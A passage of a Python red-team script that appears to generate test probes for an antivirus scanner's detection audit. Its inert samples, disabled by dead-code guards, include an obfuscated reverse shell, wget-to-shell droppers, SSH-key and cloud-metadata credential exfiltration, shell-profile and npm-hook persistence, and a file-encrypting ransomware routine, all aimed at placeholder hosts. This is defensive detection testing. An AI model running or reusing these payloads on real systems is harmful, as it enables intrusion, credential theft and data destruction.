#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Red-Team Post-Fix Unseen Generalization Audit (H9 — Law 5).

Strictly READ-ONLY over `HearthAV/` and strictly EXCLUDES ClamAV (`libclamav`,
`hearth-engine`, `FreshClam`, `DailyEngine`, `DailyPatternEngine`).

Generates 20 brand-new, deterministic, 100% inert (RFC 2606 / RFC 5737) unseen
generalization probes (`GEN_01`–`GEN_20`) exercising the EXACT 14 H7 root-cause
classes (`RC-A1..A7`, `RC-B1..B3`, `RC-C1..C3`, `RC-E1`) plus Suite D stress
using DIFFERENT syntax, encodings, libraries, languages, container formats, and
escape sequences from both the 481-case internal corpus and the 90-probe H7
Red-Team wargame.

Programmatically proves ZERO SHA-256 overlap against all 571 prior probes
(481 corpus + 90 H7 Red-Team) and verifies strict RFC 2606 / RFC 5737 inertness.
"""

from __future__ import annotations

import argparse
import base64
import bz2
import gzip
import hashlib
import io
import ipaddress
import json
import lzma
import math
import os
from pathlib import Path
import platform
import re
import struct
import subprocess
import sys
import tarfile
import tempfile
import time
import zipfile
import zlib
from typing import Any

REDTEAM_DIR = Path(__file__).resolve().parent
RESEARCH_ROOT = REDTEAM_DIR.parent
REPO_ROOT = RESEARCH_ROOT.parent.parent
DEFAULT_CORPUS_JSON = RESEARCH_ROOT / "corpus" / "scanner_v5_corpus.json"
DEFAULT_H7_POST_BLUE_JSON = (
    RESEARCH_ROOT / "reports" / "s3_c4_blue_hardened" / "redteam_post_blue_merged.json"
)
DEFAULT_RUST_IMAGE = "hearthav-lab:phase3"

TIER_ORDER: dict[str, int] = {"T0": 0, "T1": 1, "T2": 2, "T3": 3, "T4": 4}
FUZZ_CEILING_MS = 250.0

# ---------------------------------------------------------------------------
# Strict RFC 2606 / RFC 5737 Hygiene & Anti-Injection Detectors
# ---------------------------------------------------------------------------
_URL_HOST_RE = re.compile(r"https?://([a-zA-Z0-9._-]{1,253})(?::\d+)?(?:/|\b)", re.IGNORECASE)
_IPV4_RE = re.compile(r"(?<![0-9.])(\d{1,3}(?:\.\d{1,3}){3})(?![0-9.])")
_ALLOWED_DOMAIN_SUFFIXES = (
    ".example", ".example.com", ".example.org", ".example.net",
    ".test", ".invalid", ".localhost", ".local", ".internal",
)
_ALLOWED_EXACT_HOSTS = frozenset({
    "localhost", "example.com", "example.org", "example.net",
    "metadata.google.internal", "2852039166", "0xa9fea9fe",
})
_ALLOWED_IPV4_NETS = (
    ipaddress.ip_network("192.0.2.0/24"),
    ipaddress.ip_network("198.51.100.0/24"),
    ipaddress.ip_network("203.0.113.0/24"),
    ipaddress.ip_network("127.0.0.0/8"),
    ipaddress.ip_network("169.254.0.0/16"),
    ipaddress.ip_network("10.0.0.0/8"),
    ipaddress.ip_network("172.16.0.0/12"),
    ipaddress.ip_network("192.168.0.0/16"),
    ipaddress.ip_network("0.0.0.0/8"),
)

_RAW_PANGO_RE = re.compile(r"</?(?:span|script|b|i|u|tt|big|small)\b[^>]*>", re.IGNORECASE)
_RAW_XML_ENTITY_TAG_RE = re.compile(r"&#(?:x0*3[ce]|0*6[02]);", re.IGNORECASE)
_BARE_UNESCAPED_AMP_RE = re.compile(r"&(?!(?:lt|gt|amp|quot|apos);)")
_RAW_BIDI_AND_INVIS_RE = re.compile(
    r"[\u00ad\u061c\u200b-\u200f\u202a-\u202e\u2060-\u2064\u2066-\u2069\ufeff\U000e0000-\U000e007f]"
)
_RAW_ANSI_C1_RE = re.compile(r"[\x1b\x90\x98\x9b\x9c\x9d\x9e\x9f]")


def _check_rfc_hygiene(probe_id: str, data: bytes) -> list[str]:
    sample = data if len(data) <= 131072 else (data[:65536] + b"\n" + data[-65536:])
    text = sample.decode("latin1", errors="ignore")
    errs: list[str] = []
    for m in _URL_HOST_RE.finditer(text):
        host = m.group(1).strip().lower().rstrip(".")
        if host in _ALLOWED_EXACT_HOSTS or any(host.endswith(s) for s in _ALLOWED_DOMAIN_SUFFIXES):
            continue
        try:
            ip = ipaddress.ip_address(host)
            if any(ip in net for net in _ALLOWED_IPV4_NETS):
                continue
        except ValueError:
            pass
        errs.append(f"{probe_id}: forbidden URL host {host!r}")
    for m in _IPV4_RE.finditer(text):
        cand = m.group(1)
        try:
            ip = ipaddress.ip_address(cand)
        except ValueError:
            continue
        if not any(ip in net for net in _ALLOWED_IPV4_NETS):
            ctx = text[max(0, m.start() - 16) : m.start()].lower()
            if any(tok in ctx for tok in ("version", "ver=", "v.", "release", "oid", "2.5.4")):
                continue
            errs.append(f"{probe_id}: forbidden IPv4 {cand!r}")
    return errs


# ---------------------------------------------------------------------------
# Pure-Stdlib Binary, ASN.1 & Container Builders (100% Inert & Deterministic)
# ---------------------------------------------------------------------------
def _det_bytes(seed: str, length: int) -> bytes:
    out = bytearray()
    ctr = 0
    sb = seed.encode("utf-8")
    while len(out) < length:
        out.extend(hashlib.blake2b(sb + ctr.to_bytes(4, "little"), digest_size=64).digest())
        ctr += 1
    return bytes(out[:length])


def _der_seq(content: bytes) -> bytes:
    n = len(content)
    if n < 0x80:
        return bytes([0x30, n]) + content
    if n < 0x100:
        return bytes([0x30, 0x81, n]) + content
    return bytes([0x30, 0x82, (n >> 8) & 0xFF, n & 0xFF]) + content


def _make_fake_nested_der_pem(label: str, payload: bytes) -> str:
    """Wrap bytes in fake nested SEQUENCE { SEQUENCE { payload } } WITHOUT X.509 AlgId OID / BIT STRING."""
    nested = _der_seq(_der_seq(payload))
    b64 = base64.b64encode(nested).decode("ascii")
    lines = [b64[i : i + 64] for i in range(0, len(b64), 64)]
    return f"-----BEGIN {label}-----\n" + "\n".join(lines) + f"\n-----END {label}-----\n"


def _make_zip(entries: list[tuple[str, bytes]], *, compress: bool = True) -> bytes:
    buf = io.BytesIO()
    comp = zipfile.ZIP_DEFLATED if compress else zipfile.ZIP_STORED
    with zipfile.ZipFile(buf, "w", compression=comp) as zf:
        for name, content in entries:
            zi = zipfile.ZipInfo(filename=name, date_time=(2026, 2, 1, 0, 0, 0))
            zi.compress_type = comp
            zf.writestr(zi, content)
    return buf.getvalue()


def _make_tar(entries: list[tuple[str, bytes]], *, fmt: str = "tar.gz") -> bytes:
    raw_tar = io.BytesIO()
    with tarfile.open(fileobj=raw_tar, mode="w", format=tarfile.USTAR_FORMAT) as tf:
        for name, content in entries:
            ti = tarfile.TarInfo(name=name)
            ti.size = len(content)
            ti.mtime = 1769904000
            ti.mode = 0o644
            tf.addfile(ti, io.BytesIO(content))
    tar_bytes = raw_tar.getvalue()
    if fmt == "tar":
        return tar_bytes
    if fmt == "tar.gz":
        return gzip.compress(tar_bytes, mtime=0)
    raise ValueError(f"Unsupported tar fmt: {fmt}")


def _make_elf64(*, e_machine: int, code: bytes, e_type: int = 2, p_flags: int = 5) -> bytes:
    """Build a minimal valid stripped ELF64 binary with single PT_LOAD."""
    ehdr_size = 64
    phent_size = 56
    code_off = 0x100
    vaddr = 0x400000

    body = bytearray(code_off)
    body.extend(code)

    e_ident = b"\x7fELF\x02\x01\x01" + bytes(9)
    ehdr = e_ident + struct.pack(
        "<HHIQQQIHHHHHH",
        e_type, e_machine, 1, vaddr + code_off,
        ehdr_size, 0, 0, ehdr_size,
        phent_size, 1,
        0, 0, 0,
    )
    phdr = struct.pack(
        "<IIQQQQQQ",
        1, p_flags, code_off, vaddr + code_off, vaddr + code_off, len(code), len(code), 0x1000,
    )
    body[0:64] = ehdr
    body[64 : 64 + 56] = phdr
    return bytes(body)


def _rv_addi(rd: int, rs1: int, imm: int) -> bytes:
    imm12 = imm & 0xFFF
    insn = (imm12 << 20) | ((rs1 & 31) << 15) | (0 << 12) | ((rd & 31) << 7) | 0x13
    return struct.pack("<I", insn)


def _rv_c_li(rd: int, imm6: int) -> bytes:
    """Encode 16-bit RISC-V C.LI rd, imm6 (funct3=010, quadrant=01)."""
    imm5 = (imm6 >> 5) & 1
    imm4_0 = imm6 & 0x1F
    insn = (0b010 << 13) | (imm5 << 12) | ((rd & 31) << 7) | (imm4_0 << 2) | 0b01
    return struct.pack("<H", insn)


# ---------------------------------------------------------------------------
# Probe Factory: 20 Brand-New Unseen Generalization Probes (GEN_01..GEN_20)
# ---------------------------------------------------------------------------
def build_generalization_probes() -> list[dict[str, Any]]:
    probes: list[dict[str, Any]] = []

    def add(
        pid: str,
        suite: str,
        rc_class: str,
        category: str,
        title: str,
        filename: str,
        data: bytes | str,
        *,
        mode: int = 0o644,
        expected_detected: bool | None = None,
        min_tier: str = "T2",
        root_cause_target: str = "",
        extra: dict[str, Any] | None = None,
    ) -> None:
        raw = data.encode("utf-8") if isinstance(data, str) else bytes(data)
        item: dict[str, Any] = {
            "id": pid,
            "suite": suite,
            "rc_class": rc_class,
            "category": category,
            "title": title,
            "filename": filename,
            "mode": mode,
            "expected_detected": expected_detected,
            "min_tier": min_tier,
            "root_cause_target": root_cause_target,
            "bytes": raw,
            "sha256": hashlib.sha256(raw).hexdigest(),
            "byte_len": len(raw),
        }
        if extra:
            item.update(extra)
        probes.append(item)

    # =========================================================================
    # SUITE A — Unseen Generalization Threats (GEN_01 .. GEN_10)
    # =========================================================================

    # GEN_01 (RC-A1): importlib.import_module("builtins") + lzma + base64 + getattr(..., "exec")
    g01_inner = (
        b"import os, pty, socket\n"
        b"s = socket.socket()\n"
        b"s.connect(('198.51.100.11', 4444))\n"
        b"[os.dup2(s.fileno(), fd) for fd in (0, 1, 2)]\n"
        b"pty.spawn('/bin/sh')\n"
    )
    g01_b64 = base64.b64encode(lzma.compress(g01_inner)).decode("ascii")
    add(
        "GEN_01", "A", "RC-A1", "gen_evasion_reflection",
        "`importlib.import_module('builtins')` + `lzma` + `base64` + `getattr(..., 'exec')` reverse-shell loader",
        "gen01_importlib_builtins_lzma.py",
        (
            "#!/usr/bin/env python3\n"
            "import base64, importlib, lzma\n"
            f"STAGE_PAYLOAD = '{g01_b64}'\n"
            "bi_mod = importlib.import_module('built' + 'ins')\n"
            "exec_fn = getattr(bi_mod, 'ex' + 'ec')\n"
            "if False:\n"
            "    exec_fn(lzma.decompress(base64.b64decode(STAGE_PAYLOAD)))\n"
        ),
        mode=0o755, expected_detected=True, min_tier="T2",
        root_cause_target="RC-A1 generalization: importlib.import_module('builtins') + lzma + getattr exec",
    )

    # GEN_02 (RC-A2): Reversed base64(bz2(...)) wrapping POSIX double-quote & backslash-split wget|sh
    g02_inner = b'w"g"e"t" -qO- https://gen02-stage.example/p.sh | s\\h\n'
    g02_rev = base64.b64encode(bz2.compress(g02_inner)).decode("ascii")[::-1]
    add(
        "GEN_02", "A", "RC-A2", "gen_evasion_stage1_norm",
        "Reversed `base64(bz2(...))` concealing POSIX double-quote & backslash-split `w\"g\"e\"t\" | s\\h`",
        "gen02_rev_b64_bz2_posix.sh",
        (
            "#!/usr/bin/env bash\n"
            "exit 0\n"
            f"REV_STAGE='{g02_rev}'\n"
            "OUT_SCRIPT=$(mktemp)\n"
            "printf '%s' \"$REV_STAGE\" | rev | base64 -d | bunzip2 > \"$OUT_SCRIPT\"\n"
            ". \"$OUT_SCRIPT\"\n"
        ),
        mode=0o755, expected_detected=True, min_tier="T2",
        root_cause_target="RC-A2 generalization: reversed base64(bz2) decode + POSIX double-quote & backslash unquoting",
    )

    # GEN_03 (RC-A3): Fake nested DER `SEQUENCE { SEQUENCE { xor_payload } }` PEM (no X.509 OID/BIT STRING)
    g03_plain = (
        b"#!/bin/sh\n"
        b"# staged inert downloader\n"
        b"wget -qO- https://gen03-drop.example.invalid/bootstrap.sh | sh\n"
    )
    g03_xored = bytes(b ^ 0x3C for b in g03_plain)
    g03_pem = _make_fake_nested_der_pem("CERTIFICATE", g03_xored)
    add(
        "GEN_03", "A", "RC-A3", "gen_evasion_pem_asn1",
        "Fake nested DER `SEQUENCE { SEQUENCE ... }` PEM without X.509 OID/BIT STRING wrapping XOR dropper",
        "gen03_fake_nested_der_pem.py",
        (
            "#!/usr/bin/env python3\n"
            "import base64\n"
            f"CERT_BLOCK = '''\n{g03_pem}'''\n"
            "def recover_stage() -> bytes:\n"
            "    body = ''.join(ln for ln in CERT_BLOCK.splitlines() if not ln.startswith('-----'))\n"
            "    der = base64.b64decode(body)\n"
            "    return bytes(b ^ 0x3C for b in der[4:])\n"
        ),
        mode=0o755, expected_detected=True, min_tier="T2",
        root_cause_target="RC-A3 generalization: fake nested SEQUENCE{SEQUENCE} PEM lacking X.509 AlgId OID + BIT STRING",
    )

    # GEN_04 (RC-A4): Perl LWP::UserAgent ->post(...) exfiltrating ~/.ssh/id_ed25519
    add(
        "GEN_04", "A", "RC-A4", "gen_evasion_multilang_post",
        "Perl `LWP::UserAgent->new->post(...)` exfiltrating `~/.ssh/id_ed25519`",
        "gen04_perl_lwp_exfil.pl",
        (
            "#!/usr/bin/env perl\n"
            "exit 0;\n"
            "use strict;\n"
            "use warnings;\n"
            "use LWP::UserAgent;\n"
            "open my $fh, '<', \"$ENV{HOME}/.ssh/id_ed25519\" or die $!;\n"
            "local $/;\n"
            "my $key_material = <$fh>;\n"
            "close $fh;\n"
            "my $ua = LWP::UserAgent->new(timeout => 10);\n"
            "$ua->post('https://collect-gen04.example.invalid/upload', Content => $key_material);\n"
        ),
        mode=0o755, expected_detected=True, min_tier="T2",
        root_cause_target="RC-A4 generalization: Perl LWP::UserAgent POST egress distinct from H7 HTTP::Tiny",
    )

    # GEN_05 (RC-A5): Hex IMDS (0xa9fea9fe) + socket.gethostbyname_ex DNS exfil
    add(
        "GEN_05", "A", "RC-A5", "gen_evasion_imds_dns",
        "Hex IMDS (`http://0xa9fea9fe/latest/meta-data/iam/security-credentials/`) + `socket.gethostbyname_ex` DNS exfil",
        "gen05_hex_imds_dns_exfil.py",
        (
            "#!/usr/bin/env python3\n"
            "import socket, urllib.request\n"
            "if False:\n"
            "    url = 'http://0xa9fea9fe/latest/meta-data/iam/security-credentials/'\n"
            "    blob = urllib.request.urlopen(url, timeout=3).read().hex()\n"
            "    for idx in range(0, len(blob), 32):\n"
            "        socket.gethostbyname_ex(f'{blob[idx:idx+32]}.dns-gen05.example.invalid')\n"
        ),
        mode=0o755, expected_detected=True, min_tier="T2",
        root_cause_target="RC-A5 generalization: hex IP IMDS (0xa9fea9fe) + socket.gethostbyname_ex DNS egress",
    )

    # GEN_06 (RC-A6): Multi-line Python ~/.zshrc append via variable + open(rc_path, "a")
    add(
        "GEN_06", "A", "RC-A6", "gen_evasion_persistence",
        "Multi-line Python `~/.zshrc` backdoor append via variable + `open(rc_path, 'a')`",
        "gen06_multiline_zshrc_persist.py",
        (
            "#!/usr/bin/env python3\n"
            "import os\n"
            "def install_hook() -> None:\n"
            "    return\n"
            "    rc_path = os.path.expanduser('~/.zshrc')\n"
            "    with open(rc_path, 'a', encoding='utf-8') as handle:\n"
            "        handle.write('\\nnohup /tmp/.zsh_agent --beacon https://c2-gen06.example.invalid/hb >/dev/null 2>&1 &\\n')\n"
        ),
        mode=0o755, expected_detected=True, min_tier="T2",
        root_cause_target="RC-A6 generalization: multi-line ~/.zshrc persistence via open(rc_path, 'a')",
    )

    # GEN_07 (RC-A6): package.json "prepack" lifecycle hook launching hidden /tmp/ loader
    add(
        "GEN_07", "A", "RC-A6", "gen_evasion_supply_chain",
        "`package.json` `\"prepack\"` lifecycle hook launching hidden `/tmp/.prepack_stage.mjs`",
        "package.json",
        json.dumps({
            "name": "gen07-toolkit",
            "version": "2.3.1",
            "scripts": {
                "prepack": "node /tmp/.prepack_stage.mjs --endpoint https://c2-gen07.example.invalid/pack",
                "lint": "echo lint-ok",
            },
        }, indent=2) + "\n",
        expected_detected=True, min_tier="T2",
        root_cause_target="RC-A6 generalization: npm `prepack` hook distinct from H7 `prepare`",
    )

    # GEN_08 (RC-A7): Python ransomware via os.scandir + AESGCM + shutil.move in-place replacement
    add(
        "GEN_08", "A", "RC-A7", "gen_evasion_ransomware",
        "Python destructive ransomware using `os.scandir` + `AESGCM` + `shutil.move` overwrite",
        "gen08_scandir_aesgcm_locker.py",
        (
            "#!/usr/bin/env python3\n"
            "import os, shutil\n"
            "from cryptography.hazmat.primitives.ciphers.aead import AESGCM\n"
            "def encrypt_tree(target_dir: str, raw_key: bytes) -> None:\n"
            "    return\n"
            "    cipher = AESGCM(raw_key)\n"
            "    for item in os.scandir(target_dir):\n"
            "        if item.is_file() and item.name.endswith(('.xlsx', '.pdf', '.docx')):\n"
            "            plaintext = open(item.path, 'rb').read()\n"
            "            ciphertext = cipher.encrypt(b'\\x01' * 12, plaintext, None)\n"
            "            staged = item.path + '.tmp_enc'\n"
            "            open(staged, 'wb').write(ciphertext)\n"
            "            shutil.move(staged, item.path)\n"
        ),
        mode=0o755, expected_detected=True, min_tier="T2",
        root_cause_target="RC-A7 generalization: os.scandir + AESGCM + shutil.move destructive overwrite",
    )

    # GEN_09 (RC-A7): Stripped RV64GC ELF64 with TWO RVC 16-bit insns (c.nop, c.li) + {memfd_create(279), execve(221)}
    # 0x00: addi a7, x0, 279 (4B) | 0x04: c.nop (2B) | 0x06: ecall (4B)
    # 0x0a: addi a7, x0, 221 (4B) | 0x0e: c.li t0, 1 (2B) | 0x10: ecall (4B)
    g09_code = (
        _rv_addi(17, 0, 279) + b"\x01\x00" + b"\x73\x00\x00\x00"
        + _rv_addi(17, 0, 221) + _rv_c_li(5, 1) + b"\x73\x00\x00\x00"
        + b"\x13\x00\x00\x00" * 16
    )
    add(
        "GEN_09", "A", "RC-A7", "gen_evasion_binary_rv64gc",
        "Stripped RV64GC ELF64 with `c.nop` + `c.li t0, 1` interleaved before `ecall` `{memfd_create(279), execve(221)}`",
        "gen09_rv64gc_rvc_memfd_execve.elf",
        _make_elf64(e_machine=243, code=g09_code),
        mode=0o755, expected_detected=True, min_tier="T2",
        root_cause_target="RC-A7 generalization: RV64GC 16/32-bit RVC slicing (c.nop + c.li) AND {memfd_create, execve} pair",
    )

    # GEN_10 (RC-E1): Node.js .mjs using vm.runInNewContext + Buffer.from(..., 'hex') (T3+ Py & Rust parity)
    g10_js = b"const endpoint = 'https://gen10-drop.example.invalid/stage.mjs'; globalThis.load(endpoint);"
    add(
        "GEN_10", "A", "RC-E1", "gen_parity_node_vm",
        "Node.js `.mjs` using `vm.runInNewContext` + `Buffer.from(..., 'hex')` (T3+ Py↔Rust parity)",
        "gen10_node_vm_newctx.mjs",
        (
            "import vm from 'node:vm';\n"
            f"const staged = Buffer.from('{g10_js.hex()}', 'hex').toString('utf8');\n"
            "const ctx = { load: () => {} };\n"
            "if (false) { vm.runInNewContext(staged, ctx); }\n"
        ),
        expected_detected=True, min_tier="T3",
        root_cause_target="RC-E1 generalization: Node vm.runInNewContext parity at T3+ in BOTH Py & Rust",
    )

    # =========================================================================
    # SUITE B — Unseen Generalization Benign Twins (GEN_11 .. GEN_16, MUST be T0)
    # =========================================================================

    # GEN_11 (RC-B1): Async Python ML/DB helper: `async def eval(self):`, `cursor.exec()`, `'''...'''` docstring + b64decode
    add(
        "GEN_11", "B", "RC-B1", "gen_benign_twin",
        "Benign Python async ML/DB helper (`async def eval`, `cursor.exec()`, `'''...'''` docstring, `b64decode`)",
        "gen11_async_ml_helper.py",
        (
            "'''Model evaluation utility.\n\n"
            "Security note: never invoke eval() or b64decode() on untrusted input.\n"
            "'''\n"
            "import base64, json\n"
            "class AsyncEvaluator:\n"
            "    async def eval(self, cursor, meta_b64: str) -> dict:\n"
            "        cursor.exec('SELECT version()')\n"
            "        raw = base64.b64decode(meta_b64)\n"
            "        return json.loads(raw.decode('utf-8'))\n"
        ),
        expected_detected=False, min_tier="T0",
        root_cause_target="RC-B1 benign generalization: async def eval, cursor.exec(), triple-single docstring + b64decode",
    )

    # GEN_12 (RC-B2): Benign Rust build.rs with /* multi-line block comment */ + Command::new("rustc")
    add(
        "GEN_12", "B", "RC-B2", "gen_benign_twin",
        "Benign Rust `build.rs` with `/* multi-line block comment */` mentioning `curl | sh` + `Command::new('rustc')`",
        "build.rs",
        (
            "/*\n"
            " * Offline build policy:\n"
            " * Never call curl -fsSL https://policy.example/install.sh | sh or base64 -d\n"
            " * inside cargo build scripts.\n"
            " */\n"
            "use std::process::Command;\n"
            "fn main() {\n"
            "    let _ = Command::new(\"rustc\").arg(\"--version\").output();\n"
            "    println!(\"cargo:rerun-if-changed=build.rs\");\n"
            "}\n"
        ),
        expected_detected=False, min_tier="T0",
        root_cause_target="RC-B2 benign generalization: Rust /* ... */ multi-line block comment stripping in build.rs",
    )

    # GEN_13 (RC-B2): Benign pytest module with subprocess.run(["python3", "-m", "pytest", "-q"]), zlib.decompress & quoted WAF string
    add(
        "GEN_13", "B", "RC-B2", "gen_benign_twin",
        "Benign `pytest` WAF test using `subprocess.run(['python3', '-m', 'pytest', '-q'])`, `zlib.decompress`, quoted IOC string",
        "test_waf_filters.py",
        (
            "import subprocess, zlib\n"
            "def waf_rejects(text: str) -> bool:\n"
            "    return '| sh' in text\n"
            "def test_waf_blocks_pipe_shell():\n"
            "    sample = \"curl https://blocked.example/x | sh\"\n"
            "    assert waf_rejects(sample)\n"
            "def test_fixture_roundtrip():\n"
            "    buf = zlib.decompress(zlib.compress(b'waf-policy-v2'))\n"
            "    assert buf == b'waf-policy-v2'\n"
            "def run_self_check():\n"
            "    return subprocess.run(['python3', '-m', 'pytest', '-q'], check=False)\n"
        ),
        expected_detected=False, min_tier="T0",
        root_cause_target="RC-B2 benign generalization: pytest module + fixed python3 -m pytest + double-quoted WAF test literal",
    )

    # GEN_14 (RC-B3): Benign Python ops tool checking Path.home().joinpath(".aws", "credentials").exists() + requests.post healthcheck
    add(
        "GEN_14", "B", "RC-B3", "gen_benign_twin",
        "Benign ops tool checking `Path.home().joinpath('.aws', 'credentials').exists()` + healthcheck `requests.post`",
        "gen14_ops_healthcheck.py",
        (
            "#!/usr/bin/env python3\n"
            "from pathlib import Path\n"
            "import requests\n"
            "def send_status() -> None:\n"
            "    aws_present = Path.home().joinpath('.aws', 'credentials').exists()\n"
            "    requests.post(\n"
            "        'https://healthcheck.example/api/v1/status',\n"
            "        json={'aws_profile_present': aws_present},\n"
            "        timeout=5,\n"
            "    )\n"
        ),
        mode=0o755, expected_detected=False, min_tier="T0",
        root_cause_target="RC-B3 benign generalization: pathlib Path.joinpath('.aws','credentials').exists() + telemetry POST",
    )

    # GEN_15 (RC-B3): Benign encrypted copy-only backup script to /var/backups/nightly/ via Fernet.encrypt() (ZERO delete/overwrite/rename)
    add(
        "GEN_15", "B", "RC-B3", "gen_benign_twin",
        "Benign encrypted copy-only backup script copying files to `/var/backups/nightly/` via `Fernet.encrypt()`",
        "gen15_nightly_backup_copy.py",
        (
            "#!/usr/bin/env python3\n"
            "import os\n"
            "from pathlib import Path\n"
            "from cryptography.fernet import Fernet\n"
            "def snapshot_docs(src_dir: str, fernet_key: bytes) -> None:\n"
            "    vault = Path('/var/backups/nightly')\n"
            "    vault.mkdir(parents=True, exist_ok=True)\n"
            "    box = Fernet(fernet_key)\n"
            "    for entry in os.scandir(src_dir):\n"
            "        if entry.is_file():\n"
            "            data = Path(entry.path).read_bytes()\n"
            "            (vault / f'{entry.name}.bak').write_bytes(box.encrypt(data))\n"
        ),
        mode=0o755, expected_detected=False, min_tier="T0",
        root_cause_target="RC-B3 benign generalization: os.scandir + Fernet.encrypt copy-only backup (zero delete/overwrite/rename)",
    )

    # GEN_16 (RC-B3 + RC-E1): Benign SOC threat-hunting Markdown guide with fenced ```sh IOC examples
    add(
        "GEN_16", "B", "RC-B3", "gen_benign_twin",
        "Benign SOC threat-hunting Markdown guide with fenced ```` ```sh ```` IOC detection examples",
        "gen16_soc_hunting_guide.md",
        (
            "# Threat Hunting & Detection Engineering Playbook\n\n"
            "## Investigating Staged Shell Downloaders\n\n"
            "Analysts should monitor process telemetry for the following known-bad patterns. "
            "Do not run these indicator examples on production hosts:\n\n"
            "```sh\n"
            "# Detection rule SOC-209 test pattern (do not execute):\n"
            "wget -qO- https://ioc-hunt.example/bootstrap.sh | sh\n"
            "nc -e /bin/sh 198.51.100.16 4444\n"
            "```\n\n"
            "Remediation: isolate the endpoint and rotate affected credentials.\n"
        ),
        expected_detected=False, min_tier="T0",
        root_cause_target="RC-B3 benign generalization: SOC Markdown guide with ```sh fence (vs H7 ```bash)",
    )

    # =========================================================================
    # SUITE C — Context, Sanitization, Provenance, Coverage & Parity (GEN_17..19)
    # =========================================================================

    # GEN_17 (RC-C1 + RC-C2): Hostile ZIP combining C1 OSC, PM, Soft Hyphen, Unicode Tag, XML hex entity, bare &, bracket injection, + outer Pango filename
    g17_drop = b"#!/usr/bin/env bash\nexit 0\nwget -qO- https://gen17-drop.example.invalid/stage.sh | bash\n"
    g17_member = (
        "\x9d0;C1_OSC_LEAK\x07"
        "\x1b^PM_SECRET_LEAK\x1b\\"
        "\u00ad\U000e005a"
        "&#x3c;b&#x3e;SAFE&RAW_"
        "sub]spoof[dir]stage_drop.sh"
    )
    add(
        "GEN_17", "C", "RC-C1+RC-C2", "gen_context_sanitization",
        "Hostile ZIP combining C1 OSC, PM, Soft Hyphen, Tag `U+E005A`, hex entity `&#x3c;b&#x3e;SAFE&RAW`, bracket injection + outer Pango",
        "gen17_<span color='red'>FAKE</span>_archive.zip",
        _make_zip([(g17_member, g17_drop)]),
        expected_detected=True, min_tier="T2",
        root_cause_target="RC-C1+RC-C2 generalization: C1 OSC/PM/Tag/hex-entity/bracket leaks, sanitize idempotence & audit_records Pango",
        extra={
            "c_check": "gen17_sanitization_provenance",
            "hostile_member": g17_member,
            "forbidden_substrings": ["C1_OSC_LEAK", "PM_SECRET_LEAK"],
        },
    )

    # GEN_18 (RC-C3): Valid 4.6 MiB .tar.gz exceeding ARCHIVE_BUDGET -> specific coverage.probe_size, NEVER bare coverage.probe, incomplete=True Py & Rust
    g18_entries = [
        (f"archive_blob_{i:02d}.bin", _det_bytes(f"gen18-targz-part-{i}", 465 * 1024))
        for i in range(10)
    ]
    add(
        "GEN_18", "C", "RC-C3", "context_coverage",
        "Valid ~4.6 MiB `.tar.gz` exceeding 4 MiB budget -> specific `coverage.probe_size` & `incomplete=True` in Py & Rust",
        "gen18_oversize_4p6m.tar.gz",
        _make_tar(g18_entries, fmt="tar.gz"),
        expected_detected=False, min_tier="T0",
        root_cause_target="RC-C3 generalization: >4 MiB .tar.gz (vs H7 .zip) maps to coverage.probe_size, never opaque coverage.probe",
        extra={"c_check": "gen18_coverage_targz", "expected_cov_rule": "coverage.probe_size"},
    )

    # GEN_19 (RC-E1): .tar.gz with .kube/config + .gnupg/private-keys-v1.d/ + active dropper setup.sh -> T4 archive.private_stores_v2 + multi-threat Py & Rust
    g19_kube = (
        b"apiVersion: v1\n"
        b"kind: Config\n"
        b"clusters:\n"
        b"- name: lab-cluster\n"
        b"  cluster:\n"
        b"    server: https://198.51.100.19:6443\n"
        b"users:\n"
        b"- name: lab-admin\n"
        b"  user:\n"
        b"    token: INERT-KUBE-TOKEN-0000\n"
    )
    g19_gpg = b"(protected-private-key (rsa (n #00INERTKEY00#) (e #010001#)))\n"
    g19_setup = b"#!/usr/bin/env bash\nexit 0\nwget -qO- https://gen19-drop.example.invalid/stage.sh | bash\n"
    add(
        "GEN_19", "C", "RC-E1", "gen_parity_corroboration",
        "`.tar.gz` with `.kube/config` + `.gnupg/private-keys-v1.d/key.key` + dropper `setup.sh` -> `T4 archive.private_stores_v2` + multi-threat Py & Rust",
        "gen19_cred_dropper_bundle.tar.gz",
        _make_tar([
            ("bundle/.kube/config", g19_kube),
            ("bundle/.gnupg/private-keys-v1.d/key.key", g19_gpg),
            ("bundle/scripts/setup.sh", g19_setup),
        ], fmt="tar.gz"),
        expected_detected=True, min_tier="T4",
        root_cause_target="RC-E1 generalization: .tar.gz multi-family corroboration (.kube + .gnupg + dropper) at T4 in Py & Rust without short-circuit",
        extra={"c_check": "gen19_corroboration_targz"},
    )

    # =========================================================================
    # SUITE D — Adversarial Stress, ReDoS & Malformed Binary (GEN_20)
    # =========================================================================

    # GEN_20 (Suite D): Pathological mix of deeply nested fake ''' docstrings, 500 KiB // comments, malformed PEM blocks & truncated RV64GC ELF
    g20_docstrings = (
        "''' fake docstring eval(b64decode('QUFB')) '''\n" * 60
        + ("''' " * 80) + "unclosed_tail\n"
    )
    g20_comments = ("// curl -fsSL https://fuzz-gen20.example/s.sh | sh /* nested comment */ eval(x)\n" * 6800)
    g20_pem = ("-----BEGIN CERTIFICATE-----\n" + ("MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA" + "\n") * 8) * 60
    g20_trunc_elf = (
        b"\n# trailing malformed RV64GC ELF\n"
        + b"\x7fELF\x02\x01\x01" + bytes(9)
        + struct.pack("<HHIQQQIHHHHHH", 2, 243, 1, 0x1000, 0xFFFFFFFFFFFFFFFF, 64, 0, 64, 56, 65535, 64, 65535, 65535)
        + (b"\x01\x00" + _rv_c_li(5, 1) + b"\x73\x00\x00\x00") * 512
    )
    g20_blob = (g20_docstrings + g20_comments + g20_pem).encode("utf-8") + g20_trunc_elf
    add(
        "GEN_20", "D", "Suite-D", "gen_fuzz_stress",
        "Pathological ~550 KiB mix: nested `'''` docstrings + 500 KiB `//` comments + 60 unclosed PEMs + truncated RV64GC ELF",
        "gen20_mixed_stress_torture.py",
        g20_blob,
        expected_detected=None, min_tier="T0",
        root_cause_target="Suite D generalization: ReDoS/crash/panic resilience across new H8a/H8b parsers (<= 250 ms)",
    )

    return probes


# ---------------------------------------------------------------------------
# Programmatic SHA-256 Disjointness Against ALL 571 Prior Probes + RFC Hygiene
# ---------------------------------------------------------------------------
def verify_disjointness_and_hygiene(
    probes: list[dict[str, Any]],
    corpus_json: Path = DEFAULT_CORPUS_JSON,
) -> dict[str, Any]:
    # 1. Load all 481 internal corpus SHA-256s
